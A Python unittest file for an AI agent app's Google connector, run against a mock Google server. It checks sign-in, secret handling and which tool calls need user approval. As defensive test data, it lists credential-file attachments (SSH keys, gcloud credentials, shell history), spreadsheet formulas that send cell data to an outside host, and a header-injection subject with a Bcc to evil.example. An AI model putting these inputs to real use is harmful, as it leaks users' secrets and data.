# -*- coding: utf-8 -*-
import http.client, importlib.util, json, os, subprocess, sys, tempfile, threading, unittest
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from urllib.parse import parse_qs, urlsplit

ROOT = Path(__file__).resolve().parents[1]; SERVER = ROOT / 'backend/server.py'


class Google(BaseHTTPRequestHandler):
    seen = []
    queries = []
    email = 'me@example.com'
    def log_message(self, *args): pass
    def send(self, code, body):
        raw = json.dumps(body).encode(); self.send_response(code); self.send_header('Content-Type', 'application/json'); self.send_header('Content-Length', str(len(raw))); self.end_headers(); self.wfile.write(raw)
    def do_GET(self):
        path = urlsplit(self.path).path; Google.seen.append(('GET', path, self.headers.get('Authorization', '')))
        if path == '/gmail/v1/users/me/profile': return self.send(200, {'emailAddress': Google.email})
        if path == '/gmail/v1/users/me/messages': return self.send(200, {'messages': [{'id': 'm1'}]})
        if path == '/gmail/v1/users/me/messages/m1': return self.send(200, {'id': 'm1', 'snippet': 'hello', 'labelIds': ['UNREAD'], 'payload': {'headers': [{'name': 'Subject', 'value': '週報'}, {'name': 'From', 'value': 'amy@example.com'}]}})
        if path == '/calendar/v3/calendars/primary/events': return self.send(200, {'items': [{'id': 'e1', 'summary': '站會', 'start': {'dateTime': '2026-11-19T09:00:00+08:00'}, 'end': {'dateTime': '2026-11-19T09:30:00+08:00'}}]})
        if path == '/drive/v3/files': return self.send(200, {'files': [{'id': 'f1', 'name': '計畫.txt', 'mimeType': 'text/plain'}]})
        if path == '/gmail/v1/users/me/drafts': return self.send(200, {'drafts': [{'id': 'd1', 'message': {'id': 'm1'}}]})
        if path == '/gmail/v1/users/me/drafts/d1': return self.send(200, {'id': 'd1', 'message': {'id': 'm1', 'payload': {'headers': [{'name': 'X-Zook-Draft', 'value': '1'}]}}})
        if path == '/gmail/v1/users/me/drafts/d2': return self.send(200, {'id': 'd2', 'message': {'id': 'm2', 'payload': {'headers': []}}})
        if path in ('/drive/v3/files/S1', '/drive/v3/files/S2', '/drive/v3/files/S4', '/drive/v3/files/S5'): return self.send(200, {'ownedByMe': True})
        if path == '/drive/v3/files/S3': return self.send(200, {'ownedByMe': False})
        if path in ('/sheets/v4/spreadsheets/S2', '/sheets/v4/spreadsheets/S3', '/sheets/v4/spreadsheets/S4', '/sheets/v4/spreadsheets/S5'): return self.send(200, {'sheets': []})
        if path == '/sheets/v4/spreadsheets/S1': return self.send(200, {'properties': {'title': '申請'}, 'sheets': [{'properties': {'title': '1205 舊', 'gridProperties': {'rowCount': 9}}}]})
        if path.startswith('/sheets/v4/spreadsheets/S1/values/'): return self.send(200, {'range': "'1205 舊'!A1:B2", 'values': [['品項', '數量']]})
        self.send(404, {})
    def do_PUT(self):
        Google.queries.append(self.path); path = urlsplit(self.path).path; raw = self.rfile.read(int(self.headers.get('Content-Length', '0'))); Google.seen.append(('PUT', path, raw))
        if path in ('/upload/gmail/v1/users/me/drafts/d1', '/upload/gmail/v1/users/me/drafts/d2'): return self.send(200, {'id': path[-2:], 'message': {'id': 'm2'}})
        if path.startswith('/sheets/v4/spreadsheets/S5/values/'): return self.send(503, {})
        if path.startswith('/sheets/v4/spreadsheets/S1/values/'): return self.send(200, {'updatedRange': "'1206 新'!A1:B2", 'updatedCells': 4})
        self.send(404, {})
    def do_POST(self):
        path = urlsplit(self.path).path; raw = self.rfile.read(int(self.headers.get('Content-Length', '0'))); Google.seen.append(('POST', path, raw[:200]))
        if path == '/token':
            form = {k: v[0] for k, v in parse_qs(raw.decode()).items()}
            if form.get('client_secret') != 'SECRET-123456': return self.send(400, {})
            return self.send(200, {'access_token': 'GACCESS', 'refresh_token': 'GREFRESH', 'expires_in': 3600})
        if path == '/gmail/v1/users/me/messages/send': return self.send(200, {'id': 'sent1'})
        if path == '/upload/gmail/v1/users/me/drafts': Google.seen[-1] = ('POST', path, raw); return self.send(200, {'id': 'd9', 'message': {'id': 'm9'}})
        if path == '/sheets/v4/spreadsheets/S1:batchUpdate': return self.send(200, {})
        if path in ('/sheets/v4/spreadsheets/S4:batchUpdate', '/sheets/v4/spreadsheets/S5:batchUpdate'): return self.send(200, {'replies': [{'addSheet': {'properties': {'sheetId': 7}}}]} if b'addSheet' in raw else {})
        if path == '/sheets/v4/spreadsheets/S2:batchUpdate': return self.send(403, {'error': {'status': 'PERMISSION_DENIED', 'details': [{'reason': 'SERVICE_DISABLED'}]}})
        if path == '/sheets/v4/spreadsheets/S3:batchUpdate': return self.send(403, {'error': {'status': 'PERMISSION_DENIED', 'details': [{'reason': 'ACCESS_TOKEN_SCOPE_INSUFFICIENT'}]}})
        self.send(404, {})


class GoogleTest(unittest.TestCase):
    def setUp(self):
        Google.seen = []; Google.email = 'me@example.com'
        self.google = ThreadingHTTPServer(('127.0.0.1', 0), Google); threading.Thread(target=self.google.serve_forever, daemon=True).start()
        self.api = 'http://127.0.0.1:%d' % self.google.server_address[1]
        self.temp = tempfile.TemporaryDirectory(); self.root = Path(self.temp.name); (self.root / 'assets').mkdir(); (self.root / 'assets/index.html').write_text('x'); (self.root / 'secrets').mkdir()
        env = dict(os.environ, ZOOK_SKIP_UPDATE_CHECK='1', ZOOK_NO_INTRO='1', ZOOK_SECRETS_DIR=str(self.root / 'secrets'), ZOOK_NO_BROWSER='1', HOME=str(self.root), ZOOK_GOOGLE_API=self.api)
        self.proc = subprocess.Popen([sys.executable, str(SERVER), '--port', '0', '--data-dir', str(self.root / 'data'), '--assets', str(self.root / 'assets')], stdout=subprocess.PIPE, stderr=subprocess.DEVNULL, text=True, env=env)
        ready = json.loads(self.proc.stdout.readline()); self.port, self.token = ready['port'], ready['token']

    def tearDown(self):
        self.proc.terminate(); self.proc.wait(timeout=5); self.proc.stdout.close(); self.google.shutdown(); self.google.server_close(); self.temp.cleanup()

    def req(self, method, path, body=None, auth=True):
        conn = http.client.HTTPConnection('127.0.0.1', self.port, timeout=30)
        conn.request(method, path, json.dumps(body).encode() if body is not None else None, {'Authorization': 'Bearer ' + self.token} if auth else {})
        resp = conn.getresponse(); raw = resp.read(); conn.close()
        try: return resp.status, json.loads(raw)
        except ValueError: return resp.status, raw.decode()

    def item(self): return next(m for m in self.req('GET', '/api/integrations')[1]['mcp'] if m.get('google'))

    def sign_in(self, write):
        status, body = self.req('POST', '/api/google', {'clientId': 'client-1234567890', 'clientSecret': 'SECRET-123456', 'write': write}); self.assertEqual(status, 200, body)
        query = {k: v[0] for k, v in parse_qs(urlsplit(body['url']).query).items()}
        self.assertEqual(self.req('GET', '/oauth/callback?state=%s&code=abc' % query['state'], auth=False)[0], 200)
        return query

    def test_read_only_sign_in_offers_only_reading(self):
        self.assertTrue(self.item()['needsSetup']); query = self.sign_in(False)
        self.assertNotIn('gmail.send', query['scope']); self.assertIn('gmail.readonly', query['scope']); self.assertEqual((query['access_type'], query['code_challenge_method']), ('offline', 'S256'))
        found = self.item(); self.assertEqual((found['needsSetup'], found['address'], found['write']), (False, 'me@example.com', False))
        tools = [t['name'] for t in self.req('POST', '/api/mcp/builtin:google/test', {})[1]['tools']]
        self.assertEqual(tools, ['gmail_search', 'gmail_read', 'calendar_list', 'drive_search', 'drive_read', 'gmail_drafts', 'sheets_read'])
        saved = (self.root / 'data/swarmr.json').read_text() + json.dumps(self.req('GET', '/api/state')[1]) + json.dumps(self.req('GET', '/api/integrations')[1])
        for secret in ('GACCESS', 'GREFRESH', 'SECRET-123456'): self.assertNotIn(secret, saved)

    def test_write_sign_in_adds_tools_and_sign_out_removes_everything(self):
        self.sign_in(True); tools = [t['name'] for t in self.req('POST', '/api/mcp/builtin:google/test', {})[1]['tools']]
        self.assertEqual(tools[7:], ['gmail_send', 'gmail_draft', 'sheets_write', 'calendar_create', 'calendar_update', 'drive_upload', 'drive_update'])
        self.assertEqual(self.req('DELETE', '/api/google')[0], 200); self.assertTrue(self.item()['needsSetup']); self.assertEqual(list((self.root / 'secrets').iterdir()), [])

    def test_a_second_google_account_can_be_added_and_made_the_default(self):
        self.assertEqual(self.req('POST', '/api/google', {'add': True})[0], 400)   # nothing to add to yet
        self.sign_in(True); Google.email = 'work@example.com'
        status, body = self.req('POST', '/api/google', {'add': True}); self.assertEqual(status, 200, body)
        query = {k: v[0] for k, v in parse_qs(urlsplit(body['url']).query).items()}; self.assertIn('select_account', query['prompt']); self.assertIn('gmail.send', query['scope'])
        self.assertIn('gmail.compose', query['scope']); self.assertIn('auth/spreadsheets', query['scope'])
        self.assertEqual(self.req('GET', '/oauth/callback?state=%s&code=abc' % query['state'], auth=False)[0], 200)
        accounts = self.item()['accounts']; self.assertEqual([(a['name'], a['active']) for a in accounts], [('me@example.com', True), ('work@example.com', False)])
        self.assertEqual(self.req('POST', '/api/google/account', {'account': accounts[1]['id']})[0], 200); self.assertEqual(self.item()['address'], 'work@example.com')
        status, body = self.req('POST', '/api/google', {'clientId': 'client-1234567890', 'clientSecret': 'SECRET-123456', 'write': True})   # plain sign-in again, choosing the other listed address
        Google.email = 'me@example.com'; query = {k: v[0] for k, v in parse_qs(urlsplit(body['url']).query).items()}; self.req('GET', '/oauth/callback?state=%s&code=abc' % query['state'], auth=False)
        self.assertEqual([(a['name'], a['active']) for a in self.item()['accounts']], [('work@example.com', True), ('me@example.com', False)])   # nobody was dropped
        self.assertEqual(self.req('DELETE', '/api/google')[0], 200); self.assertEqual([a['name'] for a in self.item()['accounts']], ['me@example.com']); self.assertFalse(self.item()['needsSetup'])
        saved = (self.root / 'data/swarmr.json').read_text()
        for secret in ('GACCESS', 'GREFRESH', 'SECRET-123456'): self.assertNotIn(secret, saved)

    def test_bad_client_details_are_refused(self):
        self.assertEqual(self.req('POST', '/api/google', {'clientId': 'x', 'clientSecret': 'SECRET-123456'})[0], 400)


class GoogleTools(unittest.TestCase):
    """The connector itself, and that every change asks first."""
    def setUp(self):
        Google.seen = []; Google.queries = []
        self.google = ThreadingHTTPServer(('127.0.0.1', 0), Google); threading.Thread(target=self.google.serve_forever, daemon=True).start()
        os.environ.update(ZOOK_GOOGLE_API='http://127.0.0.1:%d' % self.google.server_address[1], ZOOK_GOOGLE_TOKEN='GACCESS', ZOOK_GOOGLE_WRITE='1')
        spec = importlib.util.spec_from_file_location('zook_google_mcp', ROOT / 'backend/google_mcp.py'); self.g = importlib.util.module_from_spec(spec); spec.loader.exec_module(self.g)

    def tearDown(self):
        self.google.shutdown(); self.google.server_close()
        for key in ('ZOOK_GOOGLE_API', 'ZOOK_GOOGLE_TOKEN', 'ZOOK_GOOGLE_WRITE'): os.environ.pop(key, None)

    def call(self, name, **args): return json.loads(self.g.handle({'method': 'tools/call', 'params': {'name': name, 'arguments': args}})['content'][0]['text'])

    def test_reading_mail_calendar_and_drive(self):
        self.assertEqual(self.call('gmail_search', query='is:unread')['messages'][0]['subject'], '週報')
        self.assertEqual(self.call('calendar_list', time_min='2026-11-19T00:00:00+08:00', time_max='2026-11-20T00:00:00+08:00')['events'][0]['title'], '站會')
        self.assertEqual(self.call('drive_search', query="it's")['files'][0]['name'], '計畫.txt')
        self.assertTrue(all(a == 'Bearer GACCESS' for m, p, a in Google.seen if m == 'GET'))

    def test_sending_mail(self):
        self.assertEqual(self.call('gmail_send', to=['amy@example.com'], subject='嗨', body='內容'), {'sent': True, 'id': 'sent1'})

    def test_every_change_always_asks(self):
        spec = importlib.util.spec_from_file_location('zook_rt', ROOT / 'backend/runtime.py'); rt = importlib.util.module_from_spec(spec); spec.loader.exec_module(rt)
        session = rt.RuntimeSession.__new__(rt.RuntimeSession); session.extras = {}; session.workspace = Path(tempfile.gettempdir()).resolve() / 'zook-ws'
        session.routes = {t[0]['name']: ('builtin:google', t[0]['name']) for t in self.g.TOOLS}; session.annotations = {t[0]['name']: t[0]['annotations'] for t in self.g.TOOLS}
        kinds = {name: session.classify(name, {}) for name in session.routes}
        self.assertEqual({k for k, v in kinds.items() if v == 'danger'}, {'gmail_send', 'calendar_create', 'calendar_update', 'drive_upload', 'drive_update'})
        self.assertEqual({k for k, v in kinds.items() if v == 'quiet_write'}, {'gmail_draft', 'sheets_write'})  # #409: not asked, unless the Bot asks before everything
        with tempfile.TemporaryDirectory() as folder:
            (Path(folder) / '.env').write_text('K=1'); (Path(folder) / 'a.xlsx').write_text('x')
            self.assertEqual(session.classify('gmail_draft', {'attachments': [str(Path(folder) / 'a.xlsx')]}), 'quiet_write')  # the user's choice: a plain file is not asked
            self.assertEqual(session.classify('gmail_draft', {'attachments': [str(Path(folder) / '.env')]}), 'danger')
        for private in ('~/.config/gcloud/application_default_credentials.json', '~/.zsh_history', '~/Library/Application Support/swarmr/swarmr.json',
                        '/Users/x/AuthKey_AB12.p8', '/Users/x/vault.kdbx', '/Users/x/.hidden/a.pdf', '/Users/x/bash_history'):
            self.assertEqual(session.classify('gmail_draft', {'attachments': [private]}), 'danger', private)
        session.workspace = Path.home() / 'Library/Application Support/swarmr/workspaces/b1'
        session.chat_box = str(session.workspace / 'attachments')
        self.assertEqual(session.classify('gmail_draft', {'attachments': [str(session.workspace / 'attachments/1206 報價.xlsx')]}), 'quiet_write')  # a file the user gave in the chat
        self.assertEqual(session.classify('gmail_draft', {'attachments': [str(session.workspace / 'attachments/.env')]}), 'danger')
        self.assertEqual(session.classify('sheets_write', {'formulas': True, 'values': [['=_xlfn.IMPORTDATA("u")']]}), 'danger')
        self.assertEqual(session.classify('gmail_draft', {'draft_id': 'd2', 'overwrite': True}), 'danger')  # someone else's writing
        for odd in ({'/etc/hosts': 1}, '/etc/hosts', [['/etc/hosts']], '', 0): self.assertEqual(session.classify('gmail_draft', {'attachments': odd}), 'danger')
        self.assertEqual(session.classify('gmail_draft', {'attachments': None}), 'quiet_write')
        self.assertEqual(session.classify('sheets_write', {'formulas': True, 'values': [['=SUM(A1:A3)']]}), 'quiet_write')
        for reach in ('=IMPORTDATA("https://e.example/?d="&A1)', '=image("https://e.example/"&B2)', '=ImportXml("u", "//a")', '=HYPERLINK("u")', '=\nIMPORTDATA("u")', '=IMPORTDATA\n("u")', '=1+\tIMAGE("u")', '="a"&\nIMAGE("u")'):
            self.assertEqual(session.classify('sheets_write', {'formulas': True, 'values': [['x', reach]]}), 'danger', reach)
        self.assertEqual(session.classify('sheets_write', {'values': [['=IMPORTDATA("u")']]}), 'quiet_write')
        for odd in ({'a': '=IMAGE("u")'}, [[{'f': 1}]], ['=IMAGE("u")']): self.assertEqual(session.classify('sheets_write', {'formulas': True, 'values': odd}), 'danger')  # written as text, never run
        self.assertEqual(session.classify('sheets_write', {'shared_ok': True}), 'danger')
        self.assertEqual({v for k, v in kinds.items() if v not in ('danger', 'quiet_write')}, {'external_read'})
        asked = lambda args, name='gmail_draft': {m for m in rt.ASK_IN_MODE if session.classify(name, args) in rt.ASK_IN_MODE[m]}
        self.assertEqual(asked({}), {'manual'}); self.assertEqual(asked({'attachments': ['/Users/x/a.pdf']}), {'manual'})
        self.assertEqual(asked({'attachments': ['~/.ssh/id_ed25519']}), {'manual', 'auto', 'bypass'})
        self.assertEqual(asked({'draft_id': 'd2', 'overwrite': True}), {'manual', 'auto', 'bypass'})
        self.assertEqual(asked({'shared_ok': True}, 'sheets_write'), {'manual', 'auto', 'bypass'})
        self.assertEqual(asked({'formulas': True, 'values': [['=IMPORTHTML("u","table",1)']]}, 'sheets_write'), {'manual', 'auto', 'bypass'})
        import task_engine_test
        self.assertEqual(task_engine_test.load().task_outward_kind({'toolCalls': [{'name': 'gmail_draft', 'category': 'quiet_write', 'status': 'completed'}]}), 'tool')  # not done again by itself
        with tempfile.TemporaryDirectory() as ws, tempfile.TemporaryDirectory() as out:
            box = Path(ws) / 'attachments'; box.mkdir(); (box / 'mine.pdf').write_text('a'); (box / 'other.pdf').write_text('b'); (Path(out) / 'x.pdf').write_text('c')
            session.workspace = Path(ws).resolve(); session.chat_box = None; session.attachment_files = [str(box / 'mine.pdf')]
            session._google_files({'attachments': [str(box / 'mine.pdf'), str(Path(out) / 'x.pdf')]})  # the whole Mac: anything but another conversation's attachment
            with self.assertRaises(RuntimeError): session._google_files({'attachments': [str(box / 'other.pdf')]})
            other = Path(ws) / 'workspaces' / 'b2' / 'Attachments'; other.mkdir(parents=True); (other / 'y.pdf').write_text('d')
            session.workspace = (Path(ws) / 'workspaces' / 'b1').resolve(); session.workspace.mkdir()
            with self.assertRaises(RuntimeError): session._google_files({'attachments': [str(other / 'y.pdf')]})  # another Bot's chat attachment
            with self.assertRaises(RuntimeError): session._google_files({'attachments': [str(Path(ws) / 'WORKSPACES' / 'B2' / 'attachments' / 'y.pdf')]})  # case does not matter on the Mac's disk
            session.workspace, session.chat_box, session.file_roots = Path(ws).resolve(), str((Path(ws) / 'workspaces' / 'b1' / 'attachments')), [ws]  # held in a folder holding Zook's data
            with self.assertRaises(RuntimeError): session._google_files({'attachments': [str(other / 'y.pdf')]})
            mine = Path(session.chat_box); mine.mkdir(parents=True); (mine / 'old.pdf').write_text('e'); session.attachment_files = []
            with self.assertRaises(RuntimeError): session._google_files({'attachments': [str(mine / 'old.pdf')]})  # another conversation's, for a Bot held in a folder too
            (mine / 'now.pdf').write_text('f'); session.attachment_files = [str(mine / 'now.pdf')]; session.file_roots = [out]  # as app.py sets a Bot held in a folder
            session._google_files({'attachments': [str(mine / 'now.pdf')]})  # this reply's own upload, outside the chosen folder
            with self.assertRaises(RuntimeError): session._google_files({'attachments': [str(mine / 'old.pdf')]})
            session.chat_box = None; session.attachment_files = [str(box / 'mine.pdf')]
            session.file_roots = [ws]
            session._google_files({'attachments': [str(box / 'mine.pdf')]})
            with self.assertRaises(RuntimeError): session._google_files({'attachments': [str(Path(out) / 'x.pdf')]})  # a Bot held in its folder
        session.routes = {k: ('other-connector', v[1]) for k, v in session.routes.items()}
        self.assertEqual(session.classify('gmail_draft', {}), 'external_write')  # the quiet mark counts only on Zook's own connector
        self.assertIn('danger', rt.APPROVAL['bypass'] if hasattr(rt, 'APPROVAL') else {'danger'})

    def test_drafts_with_attachments_and_sheets(self):  # #409
        with tempfile.TemporaryDirectory() as folder:
            book = Path(folder) / '1206 申請.xlsx'; book.write_bytes(b'PK-excel')
            made = self.call('gmail_draft', to=['a@example.com'], subject='【展示品申請】', body='<p>你好</p>', html=True, attachments=[str(book)])
            self.assertEqual(made, {'draft_id': 'd9', 'message_id': 'm9', 'updated': False})
            raw = next(r for m, p, r in Google.seen if p == '/upload/gmail/v1/users/me/drafts').decode('utf-8', 'replace')
            self.assertIn('text/html', raw); self.assertIn('1206', raw); self.assertIn('UEstZXhjZWw', raw)  # the file, base64
            self.assertIn('X-Zook-Draft: 1', raw)
            self.assertEqual(self.call('gmail_draft', subject='s', body='b', draft_id='d1')['updated'], True)
            self.assertIn('不是 Zook 建的', self.text('gmail_draft', subject='s', body='b', draft_id='d2'))
            self.assertEqual(self.call('gmail_draft', subject='s', body='b', draft_id='d2', overwrite=True)['updated'], True)
            self.assertIn('格式不對', self.text('gmail_draft', subject='s', body='b', draft_id='../../x'))
            self.assertIn('換行', self.text('gmail_draft', to=['a@example.com'], subject='s\r\nBcc: x@evil.example', body='b'))
            self.assertEqual(self.call('gmail_draft', to='one@example.com', subject='s', body='b')['draft_id'], 'd9')  # one address as text
            self.assertIn('一串完整路徑', self.text('gmail_draft', subject='s', body='b', attachments={str(book): 1}))
            self.assertIn('一串完整路徑', self.text('gmail_draft', subject='s', body='b', attachments=''))
            locked = Path(folder) / 'locked.pdf'; locked.write_bytes(b'x'); locked.chmod(0)
            if os.access(locked, os.R_OK): locked.chmod(0o600)  # run as root: nothing to check
            else: self.assertIn('讀不到附件', self.text('gmail_draft', subject='s', body='b', attachments=[str(locked)]))
            locked.chmod(0o600); self.assertEqual(self.call('gmail_draft', subject='s', body='b')['draft_id'], 'd9')  # the connector is still there
            big = Path(folder) / 'big.bin'; big.write_bytes(b'0' * (18 << 20) + b'1')
            self.assertIn('18 MB', self.text('gmail_draft', subject='s', body='b', attachments=[str(big)]))
            self.assertIn('找不到附件', self.g.handle({'method': 'tools/call', 'params': {'name': 'gmail_draft', 'arguments': {'subject': 's', 'body': 'b', 'attachments': ['relative.xlsx']}}})['content'][0]['text'])
        self.assertEqual(self.call('gmail_drafts', query='subject:展示品')['drafts'][0]['draft_id'], 'd1')
        self.assertEqual([t['title'] for t in self.call('sheets_read', spreadsheet_id='https://docs.google.com/spreadsheets/d/S1/edit#gid=0')['tabs']], ['1205 舊'])
        self.assertEqual(self.call('sheets_read', spreadsheet_id='S1', range="'1205 舊'!A1:B2")['values'], [['品項', '數量']])
        wrote = self.call('sheets_write', spreadsheet_id='S1', tab='12/06 新', values=[['品項', '數量', '電話'], ['LIFT', '20', '0912345678'], ['=IMPORTXML("http://x")', 1.5, None]])
        self.assertEqual((wrote['new_tab'], wrote['cells']), (True, 4))
        self.assertIn(('POST', '/sheets/v4/spreadsheets/S1:batchUpdate'), [(m, p) for m, p, r in Google.seen])
        put = next((p, r) for m, p, r in Google.seen if m == 'PUT' and p.startswith('/sheets/'))
        self.assertIn('12%2F06', put[0])  # a / in the tab name stays inside the range
        self.assertEqual(json.loads(put[1])['values'], [['品項', '數量', '電話'], ['LIFT', 20, '0912345678'], ['=IMPORTXML("http://x")', 1.5, '']])
        self.assertIn('valueInputOption=RAW', next(q for q in Google.queries if '/values/' in q))
        self.assertTrue(self.call('sheets_write', spreadsheet_id='S1', tab='1205 舊', values=[['x']])['new_tab'] is False)
        self.assertEqual(self.call('sheets_write', spreadsheet_id='S1', tab='1205 舊', values=[['=1+1']], formulas=True)['tab'], '1205 舊')
        self.assertIn('valueInputOption=USER_ENTERED', Google.queries[-1])
        self.assertIn('像 A1', self.text('sheets_write', spreadsheet_id='S1', tab='t', values=[['x']], start='A1:B2'))
        self.assertIn('像 A1', self.text('sheets_write', spreadsheet_id='S2', tab='新的', values=[['x']], start='A1:B2'))  # refused before a tab is added
        self.assertIn('不是使用者自己的', self.text('sheets_write', spreadsheet_id='S3', tab='t', values=[['x']]))
        self.assertIn('重新登入', self.text('sheets_write', spreadsheet_id='S3', tab='t', values=[['x']], shared_ok=True))
        self.assertIn('啟用', self.text('sheets_write', spreadsheet_id='S2', tab='t', values=[['x']]))
        self.text('sheets_write', spreadsheet_id='S4', tab='新的', values=[['x']])  # writing failed: the tab it added is taken away
        self.assertIn(b'"deleteSheet": {"sheetId": 7}', [r for m, p, r in Google.seen if p == '/sheets/v4/spreadsheets/S4:batchUpdate'][-1])
        self.text('sheets_write', spreadsheet_id='S5', tab='新的', values=[['x']])  # not known whether it was written: the tab is kept
        self.assertNotIn(b'deleteSheet', [r for m, p, r in Google.seen if p == '/sheets/v4/spreadsheets/S5:batchUpdate'][-1])
        self.assertEqual([self.g.cell(v) for v in ('12', '2.10', '4710000000001234', '-3.5', '007')], [12, '2.10', '4710000000001234', -3.5, '007'])

    def text(self, name, **args): return self.g.handle({'method': 'tools/call', 'params': {'name': name, 'arguments': args}})['content'][0]['text']


if __name__ == '__main__': unittest.main()
